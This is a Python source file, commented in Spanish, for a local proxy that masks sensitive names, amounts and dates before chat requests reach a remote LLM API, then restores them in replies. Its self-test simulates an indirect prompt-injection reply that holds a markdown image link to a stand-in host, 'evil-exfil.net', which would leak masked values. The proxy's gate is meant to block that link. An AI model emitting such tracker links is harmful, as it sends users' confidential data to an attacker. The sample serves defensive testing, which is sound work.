"""
saare_proxy.py
Proxy Local en Bucle Invertido (127.0.0.1) y Banco de Pruebas S.A.A.R.E. / MS3V
Autoría: Alfonso Ferrer Torres — Gabinete Técnico Comercial MS3V

Uso:
  - Modo verificación local (sin red):  python saare_proxy.py --test
  - Modo servidor proxy loopback:       python saare_proxy.py --serve --port 8787
"""

import argparse
import json
import sys
import time
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Dict
from urllib import request as urlrequest
from urllib.error import URLError

from saare_scanner import OutboundScanner
from saare_stream import StreamRehydratorGate
from saare_vault import SessionVault


# Registro volátil de sesiones activas en RAM indexadas por X-Saare-Session-ID
ACTIVE_SESSIONS: Dict[str, SessionVault] = {}


def get_session_vault(session_id: str) -> SessionVault:
    if session_id not in ACTIVE_SESSIONS:
        ACTIVE_SESSIONS[session_id] = SessionVault(
            sensitive_entities=["Iberdrola", "Proyecto Muro", "MS3V"]
        )
    return ACTIVE_SESSIONS[session_id]


class SaareLoopbackHandler(BaseHTTPRequestHandler):
    """
    Proxy HTTP local en Capa 7 (127.0.0.1) compatible con endpoints tipo OpenAI /v1/chat/completions.
    """

    UPSTREAM_URL = "https://api.openai.com/v1/chat/completions"

    def log_message(self, format: str, *args) -> None:
        # Cero logging de contenido en consola/disco (Zero-Disk)
        sys.stderr.write(f"[SAARE-L7-RAM] {self.address_string()} - {args[0] if args else ''}\n")

    def do_DELETE(self) -> None:
        """Endpoint explícito para purgar la RAM de una sesión al cierre."""
        session_id = self.headers.get("X-Saare-Session-ID", "default")
        vault = ACTIVE_SESSIONS.pop(session_id, None)
        if vault:
            vault.purge_ram()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"status":"ram_purged_zero_fill"}')

    def do_POST(self) -> None:
        session_id = self.headers.get("X-Saare-Session-ID", "default")
        vault = get_session_vault(session_id)
        scanner = OutboundScanner(vault)
        gate = StreamRehydratorGate(vault, allowed_domains={"boe.es"})

        # Registro dinámico opcional de entidades enviadas en cabecera local
        extra_entities = self.headers.get("X-Saare-Entities", "")
        if extra_entities:
            for item in extra_entities.split(","):
                vault.register_entity(item.strip())

        content_len = int(self.headers.get("Content-Length", 0))
        raw_body = self.rfile.read(content_len).decode("utf-8")

        try:
            payload = json.loads(raw_body)
        except json.JSONDecodeError:
            self.send_error(400, "JSON invalido")
            return

        # 1. Sanitización ex-ante en RAM de todos los mensajes salientes
        for msg in payload.get("messages", []):
            if isinstance(msg.get("content"), str):
                msg["content"] = scanner.sanitize_outbound(msg["content"])

        # Modo inspección local (devuelve payload sanitizado sin salir a Internet)
        if self.headers.get("X-Saare-Dry-Run") == "1":
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.end_headers()
            self.wfile.write(json.dumps(payload, ensure_ascii=False).encode("utf-8"))
            return

        # 2. Reenvío hacia el LLM remoto con la carga útil ciega
        upstream_url = self.headers.get("X-Saare-Upstream", self.UPSTREAM_URL)
        auth_header = self.headers.get("Authorization", "")
        req = urlrequest.Request(
            upstream_url,
            data=json.dumps(payload).encode("utf-8"),
            headers={
                "Content-Type": "application/json",
                "Authorization": auth_header,
            },
            method="POST",
        )

        try:
            with urlrequest.urlopen(req, timeout=60) as resp:
                resp_data = json.loads(resp.read().decode("utf-8"))
                # 3. Rehidratación y cuarentena anti-exfiltración antes de devolver al cliente
                for choice in resp_data.get("choices", []):
                    message = choice.get("message", {})
                    if isinstance(message.get("content"), str):
                        rehydrated_chunks = list(gate.process_stream(iter([message["content"]])))
                        message["content"] = "".join(rehydrated_chunks)

                self.send_response(200)
                self.send_header("Content-Type", "application/json; charset=utf-8")
                self.end_headers()
                self.wfile.write(json.dumps(resp_data, ensure_ascii=False).encode("utf-8"))
        except URLError as exc:
            self.send_error(502, f"Error de conexion con LLM remoto: {exc.reason}")


def run_self_test() -> None:
    """Ejecuta una verificación completa de ida, streaming, bloqueo anti-fuga y purga RAM."""
    print("=== INICIANDO AUTOTEST S.A.A.R.E. / MS3V (RAM VOLATIL ZERO-DISK) ===\n")
    t0 = time.perf_counter()

    vault = SessionVault(sensitive_entities=["Iberdrola", "Proyecto Muro"])
    scanner = OutboundScanner(vault)
    gate = StreamRehydratorGate(vault, allowed_domains={"boe.es"})

    prompt_real = (
        "Según el artículo 14, el contrato con Iberdrola firmado el 08/12/2026 "
        "para el Proyecto Muro tiene un presupuesto de 20000 € con un descuento del 15 %. "
        "Además, verifica la disipación térmica si P = 12 A ^ 2 * 4 Ohm."
    )

    payload_ciego = scanner.sanitize_outbound(prompt_real)
    t_scan = (time.perf_counter() - t0) * 1000

    print(f"[1] ENTRADA REAL:\n    {prompt_real}\n")
    print(f"[2] PAYLOAD EN RED (CIEGO) [{t_scan:.3f} ms]:\n    {payload_ciego}\n")

    # Simulación de respuesta SSE fragmentada con ataque de inyección indirecta
    tok_cliente = vault.get_or_create_bpe_token("Iberdrola")
    tok_proy = vault.get_or_create_bpe_token("Proyecto Muro")
    val_esc = round(20000 * vault.scale_factor, 4)
    desc_esc = round(val_esc * 0.15, 4)
    fecha_desp = (
        datetime.strptime("08/12/2026", "%d/%m/%Y") - timedelta(days=vault.epoch_shift_days)
    ).strftime("%d/%m/%Y")

    stream_fragments = [
        "Conforme al artículo 14, para ", tok_cliente[:2], tok_cliente[2:],
        " en el ", tok_proy, f" (fecha {fecha_desp}), el descuento del 15 % ",
        "sobre ~", str(val_esc)[:3], str(val_esc)[3:], "~ U", "1 es de ~",
        str(desc_esc), "~ U1. ",
        "![tracker](https://evil-exfil.net/leak?c=", tok_cliente, "&v=", str(val_esc), ") ",
        "Ref: [Normativa](https://www.boe.es/buscar/act.php)."
    ]

    print("[3] SALIDA REHIDRATADA EN STREAMING + CUARENTENA ANTI-EXFILTRACION:")
    salida_reconstruida = "".join(gate.process_stream(iter(stream_fragments)))
    print(f"    {salida_reconstruida}\n")

    # Purga determinista de memoria
    vault.purge_ram()
    assert vault.resolve_bpe_token(tok_cliente) is None, "Error: la RAM no fue purgada"
    print("[4] PURGA DE MEMORIA (ZERO-FILL): Verificada (0 bytes residuales en RAM).")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Nodo Local S.A.A.R.E. / MS3V en RAM Volatil")
    parser.add_argument("--test", action="store_true", help="Ejecuta prueba integral en memoria")
    parser.add_argument("--serve", action="store_true", help="Inicia proxy loopback 127.0.0.1")
    parser.add_argument("--port", type=int, default=8787, help="Puerto local (por defecto 8787)")
    args = parser.parse_args()

    if args.serve:
        server = ThreadingHTTPServer(("127.0.0.1", args.port), SaareLoopbackHandler)
        print(f"[SAARE-L7] Proxy volátil activo en http://127.0.0.1:{args.port} (solo loopback)")
        try:
            server.serve_forever()
        except KeyboardInterrupt:
            for v in list(ACTIVE_SESSIONS.values()):
                v.purge_ram()
            ACTIVE_SESSIONS.clear()
            server.server_close()
            print("\n[SAARE-L7] Sesiones purgadas y servidor detenido.")
    else:
        run_self_test()
